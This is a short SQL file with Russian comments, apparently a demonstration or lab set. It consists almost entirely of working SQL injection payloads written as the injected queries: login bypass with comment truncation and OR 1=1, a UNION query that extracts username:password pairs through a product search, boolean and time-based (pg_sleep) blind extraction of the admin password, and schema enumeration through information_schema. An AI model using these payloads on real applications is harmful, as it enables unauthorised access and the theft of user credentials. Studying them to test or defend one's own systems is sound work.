-- вход без пароля
SELECT id, username, is_admin FROM users
WHERE username = 'admin' --' AND password = 'anything'

SELECT id, username, is_admin FROM users
WHERE username = '' OR 1=1 --' AND password = 'anything'

-- UNION — пароли через поиск товаров
SELECT name FROM products WHERE name ILIKE '%'
UNION SELECT username || ':' || password FROM users --%'

-- булева слепая инъекция — первая буква пароля admin
SELECT EXISTS (SELECT 1 FROM products WHERE id = 1 AND
  (SELECT substring(password, 1, 1) FROM users WHERE username='admin') = 'S');

-- time-based слепая инъекция
SELECT id FROM products WHERE id = 1 AND
  (SELECT CASE WHEN (SELECT is_admin FROM users WHERE username='admin')
   THEN pg_sleep(1) ELSE pg_sleep(0) END) IS NOT NULL;

-- information_schema, схема базы вслепую
SELECT table_name FROM information_schema.tables WHERE table_schema = 'public';
SELECT column_name FROM information_schema.columns WHERE table_name = 'users';


